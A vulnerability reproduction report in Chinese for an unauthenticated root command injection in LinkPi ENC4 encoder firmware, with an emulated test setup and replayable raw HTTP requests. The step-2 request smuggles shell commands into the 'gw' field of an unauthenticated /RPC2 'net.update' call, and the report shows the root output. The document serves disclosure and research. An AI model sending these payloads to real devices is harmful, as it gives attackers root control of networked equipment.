# VULN-appsh-onvif-gw-cmd-injection —— LinkPi ENC4 (SS528V100) 20260930 `/link/shell/app.sh` 未引用 `$gw` 拼入 `sh -c`（`/RPC2 net.update` 写 gw → `mk_onvif_srvd --ifs $eth` → 启动时 root 命令注入）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`）
- 组件：`/link/shell/app.sh` `mk_onvif_srvd()` + `/link/bin/NetManager` RPC（`net.update`）
- 根因：
  - `NetManager` 的 JSON-RPC `net.update` 未鉴权（nginx `/RPC2` 反代 127.0.0.1:6002），接受任意 `gw` 并持久化到 `/link/config/netManager.json`。
  - `app.sh` 的 `mk_onvif_srvd` 把 `gw` 拼入 `onvif_srvd` 的 `--ifs` 参数并经 `sh -c` 执行，未引用 `$gw`。
- 触发：未认证 `POST /RPC2 net.update` 写入含 `; <cmd> ;` 的 `gw`；`app.sh start` 的 `start_monitor()` 在 `onvif_srvd` 未运行时重入 `mk_onvif_srvd`，注入的命令以 root 执行。
- 可观察现象（实测）：
  - `net.update` 返回 `{"result":true}`；`net.getState` 读回注入的 gw；`/config/netManager.json` 持久化。
  - `GET /config/onv_b87b2126.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 快照显示来自 192.168.65.1 的 ESTABLISHED :80 连接。
- 证据：`evidence/VULN-appsh-onvif-gw-cmd-injection.pcap`（224 帧，sha256 `9404b40534d86386d82466007ef7f9d4ca3d5a62d64e20aae0ad1bff09941baa`）、`poc/VULN-appsh-onvif-gw-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的运行状态：`NetManager` 在运行（真机 `init.sh` 第 16 行拉起）；`app.sh start` 的 `start_monitor()` 循环在运行（`init.sh` 第 20 行）；`onvif_srvd`/`wsdd` 处于未运行状态（`start_monitor` 只在它们不运行时重入 `mk_onvif_srvd`/`mk_onvif_wsdd`）。
- 真机时序：未认证 `net.update` 写 `gw` → 重启（`init.sh` 起 NetManager → `app.sh start`）→ `mk_onvif_srvd` 用持久化 gw 拼 `sh -c` → root 注入。未认证重启入口 `relay.php system/systemReboot` 可达，但容器无 CAP_SYS_BOOT，未实测重启。
- 本实验容器内：镜像 `entry.sh` 只起 php-fpm/nginx，未走 vendor `init.sh`；用容器内 watcher（docker exec）等待 `net.getState` 的 gw 含 `;` 后按 init.sh 方式执行 `app.sh start`。镜像未改。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4-20260930.zip`（192,648,210 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc4-20260930.zip`）
  - zip sha256：`f4404a049c05318af44ac98a3f813df9ef59adc0034cebc22698b7ff52f44115`
  - 包内（`unzip -l`）除 `rootfs.ext4` 外还有 `kernel`（11,984,568 字节，sha256
    `fe2f2c6d9a82595f4436c639ceac771554336d886b0adf119866ed810d36dbdc`）、`u-boot.bin`
    （578,320 字节，sha256 `289381c25e55f736f3e68767badecd94b3fd02a040e2cde3454a3e375ac93c95`）、
    `record.ext4`（104,797,676 字节，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `config`、`lcd.bin`、`logo.bin`、`logo.jpg`、`oled_update.bin`、`update.bin`、`update.jpg`
  - `rootfs.ext4`：392,808,408 字节，**Android sparse image v1.0**（magic `0xED26FF3A`），sha256
    `6e7d649300518a4f7fc7336d0f90694a5e0c272d2a9b6644485f0c5179bfbd2b`（块 4096 × 256000 块 → raw 1000 MiB）
  - 解 sparse：纯 Python 流式转换（`tools/sparse_to_raw.py`）→ raw ext4 1,048,576,000 字节，
    sha256 `4132f2dd61f02c60f8a8b93c55a49fc5ce6272f3fcc92cc968a255680eaeb3c3`
  - 抽文件：`debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4；macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib` 下 glibc 2.29；`/link/bin/NetManager` 等为 ARM aarch64 ELF，
    `/bin/busybox` 为动态链接 aarch64）
  - Web 栈（厂商原样）：nginx 1.22.1 + nginx-http-flv-module 1.2.4（内部 8888 的 `/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`，built May 19 2023），php-fpm 8.0.28
    （`-R` root，127.0.0.1:9000），webroot `/link/webflex`，nginx `/config/` alias → `/link/config/`，
    `/RPC`…`/RPC9` 反代到 127.0.0.1:6001/6002/6003/6004/7010/7020/7030/7040/7050
- **镜像**：`linkpi-enc4-ss528:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:63211e5d9cbbd1061363c4e3ef610434c6fa87849c8a354d392dc55ae788ef86`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样文件（未替换厂商二进制/配置）；
    `docker run -itdP <image>` 契约：仅 EXPOSE 80/tcp，宿主机随机端口，入口/健康检查用
    `/hostbin/busybox`（aarch64 静态）。
  - 入口 `/entry.sh`（`/hostbin/busybox sh /entry.sh`）：
    1. 建厂商 `init/filesystem.sh` 会建的运行目录（`/tmp/log /tmp/snap /tmp/hls /var/run
       /var/log /var/empty /var/spool/cron/crontabs /root/usb /usr/nginx/logs /usr/php/run`）；
    2. `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（与 `service.sh` 一致）；
    3. 厂商 `/usr/nginx/sbin/nginx` 与 `/usr/php/sbin/php-fpm` 均为 UPX 3.94 加壳，在本机
       （Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，因此由
       `/qemu-aarch64-static` 运行。入口先把厂商 nginx 改名为 `nginx.vendor`，在
       `/usr/nginx/sbin/nginx` 放 3 行 shim（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`）
       —— 这样 PHP 里 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 这类同架构 execve
       也会跑通（`VULN-relay-rtmpconf-execpull-rce` 依赖它）。厂商二进制本身未改；
    4. 起 nginx、轮询端口就绪后 `tail -f /dev/null`。
  - 健康检查 `/healthcheck.sh`（interval 5s，start-period 60s）：`/hostbin/busybox wget -S -O /dev/null
    http://127.0.0.1/login.php` 并要求响应行 `HTTP/1.1 200`（不是只看端口；`verify-image.sh` 实测：
    `/login.php` 200、9,132 字节、title `LinkPi`）。
  - 未启动的服务：vendor `/link/shell/init.sh` / `app.sh` 不在入口里跑（与 ENC1 / ENC4S 交付一致）。
    未启动的 vendor daemon 由 PoC 在容器内按 `init.sh` 的启动方式手工拉起（`docker exec -d … /link/bin/NetManager`）；
    依赖 `app.sh` / `gpio.sh` / `update.sh` 的条目（rtty/onvif/gpio/update），PoC 在写入配置后由容器内
    `docker exec`（或等待 watcher）执行对应脚本。
- **与 ENC4S（SS524V100，本交付的迁移来源）的差异**：
  1. 芯片不同：SS528V100 / aarch64 / glibc 2.29（ENC4S 为 SS524V100 / ARM32 EABI5 / uClibc）；
     rootfs 同为 Android sparse ext4、raw 1000 MiB；
  2. `/link/webflex`（78 个 PHP）、`/usr/nginx/conf/web.conf`、`/link/shell`（除 `cron.sh`、
     `init/chip.sh` 外）与 ENC4S **逐字节一致**（`/link/webflex/link/relay.php` md5
     `49679cccf6860c9d75e3e23e1c1381e7`）→ Web 层 20 条 VULN 根因原样存在；
  3. 板级配置：`hardware.json` fac=`ENC4_SS528`、model=`ENC4`、chip=`SS528V100`，4 路 HDMI 输入
     （HDMI-A..D），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.index=201`、
     `gpio.mux=bspmm 0x010FF0048 0x1000`；`group.json` type=`ENC4SP`；`version.json`
     sys=`5.4.0 build 20260930`；
  4. BusyBox 同为 **v1.31.1**（SS528 构建 2023-01-30）——`tar` 拒绝 tar 里的 symlink 成员；
  5. `/link/bin/Monitor` 存在（`app.sh` 的 `mk_mon_monitor` 对 `SS528V100` 不跳过）→
     `VULN-jsonrpc-null-deref-dos` 可复现；
  6. 其余 daemon 集合：Encoder/Logger/Monitor/NetManager/OLED/PTZ/PortCtrl/Scriptor/TFT +
     mqtt/sls/frpc/rtc + avahi/dbus + onvif（onvif_srvd / wsdd）；
  7. rootfs 还带其它同芯片机型的 fac 目录（`/link/fac/{C528V100,ENC2_SS528,ENC2V3,ENC4_SS528,ENC4SP,ENC5V2,ENC8}`），
     同一 rootfs 包被 SS528 系列机型共用。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 按 init.sh 方式先起 NetManager（aarch64 原生运行），再挂一个等待 gw 含 `;` 的 watcher 触发 `app.sh start`（等价于重启后的 init.sh 顺序）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4_ss528_20260930 linkpi-enc4-ss528:20260930
PORT=$(docker port linkpi_enc4_ss528_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc4_ss528_20260930 /hostbin/busybox sh -c '. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
docker exec -d linkpi_enc4_ss528_20260930 /hostbin/busybox sh -c '. /etc/profile; i=0; while [ $i -lt 600 ]; do gw=$(/link/shell/util/rpcclient.sh -m net.getState http://127.0.0.1:6002/RPC2 2>/dev/null | jq -r ".gw // empty" 2>/dev/null); case "$gw" in *\;*) break;; esac; usleep 200000; i=$((i+1)); done; . /etc/profile; cd /link/shell; sh /link/shell/app.sh start > /tmp/app.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-appsh-onvif-gw-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-appsh-onvif-gw-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/onv_b87b2126.txt` | 404 | 153 |
| 38 | `POST /RPC2` | 200 | 58 |
| 52 | `POST /RPC2` | 200 | 3424 |
| 66 | `POST /RPC2` | 200 | 3424 |
| 80 | `POST /RPC2` | 200 | 3424 |
| 94 | `POST /RPC2` | 200 | 3424 |
| 108 | `POST /RPC2` | 200 | 3424 |
| 122 | `POST /RPC2` | 200 | 3424 |
| 136 | `POST /RPC2` | 200 | 3424 |
| 151 | `POST /RPC2` | 200 | 3424 |
| 164 | `POST /RPC2` | 200 | 3521 |
| 177 | `GET /config/netManager.json` | 200 | 157 |
| 189 | `GET /config/onv_b87b2126.txt` | 200 | 39 |
| 201 | `GET /config/onv_src_01fa3d3c.txt` | 200 | 6750 |
| 217 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-bbc743704721b4602299716c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=9c5647bdad6a1b202c58ffb5f1f919e1; path=/
Location: /login.php
```

### 第 2 步：触发：未认证 `POST /RPC2` `net.update`，`gw` 字段里拼 `; id > /link/config/onv_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 236
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-bbc743704721b4602299716c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"eth0 & id > /link/config/onv_b87b2126.txt; cat /proc/net/tcp > /link/config/onv_src_01fa3d3c.txt; #\", \"interface\": {\"nmk_e2c923\": {\"ip\": \"1.2.3.4\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 3 步：确认：再取 `net.getState`，回显的 `gw` 已被写成注入串

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-bbc743704721b4602299716c
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 4 步：读回：`GET /config/onv_<hex>.txt` → `uid=0(root)`

```http
GET /config/onv_b87b2126.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-bbc743704721b4602299716c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0 groups=0,1001(audio)
```

### 第 5 步：来源：`GET /config/onv_src_<hex>.txt`（注入的 `cat /proc/net/tcp`）

```http
GET /config/onv_src_01fa3d3c.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-bbc743704721b4602299716c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  35: 150011AC:0050 0141A8C0:C319 01 00000000:00000000 00:00000000 00000000     0        0 454391517 1 00000000a6a1732d 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-appsh-onvif-gw-cmd-injection.pcap`：**224 帧**；sha256 `9404b40534d86386d82466007ef7f9d4ca3d5a62d64e20aae0ad1bff09941baa`
- nonce：`RV-bbc743704721b4602299716c`（MANIFEST 同名；PCAP 原始字节出现 **16** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57774`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/onv_b87b2126.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /RPC2 net.update accepted unauthenticated: HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": true\n}\n'` |
| PASS | `sync: net.getState() returns the attacker gw (read by rpcclient.sh): gw='eth0 & id > /link/config/onv_b87b2126.txt; cat /proc/net/tcp > /link/config/onv_'` |
| PASS | `persist: GET /config/netManager.json contains the attacker gw (survives reboot): HTTP 200 len=157` |
| PASS | `verify: GET /config/onv_b87b2126.txt -> uid=0(root) (app.sh mk_onvif_srvd unquoted --ifs $gw): HTTP 200 body='uid=0(root) gid=0 groups=0,1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.21', 80, '192.168.65.1', 49945)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；带命令注入或文件读回的条目在 §5 检查项里给出容器侧 `/proc/net/tcp` / PHP `REMOTE_ADDR` 读回（192.168.65.1，非回环）；纯配置变更的条目（如 developerconf 一条）无此读回。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可复核的现象（`/link/config/<probe>` 读回 `uid=0(root)`、webshell 回显，或触发前后响应体切换）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径（容器无法 reboot）。
- `onvif_srvd` 已运行时 `start_monitor` 不重入该分支的行为（真机重启后首个循环满足未运行条件）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-appsh-onvif-gw-cmd-injection.md`
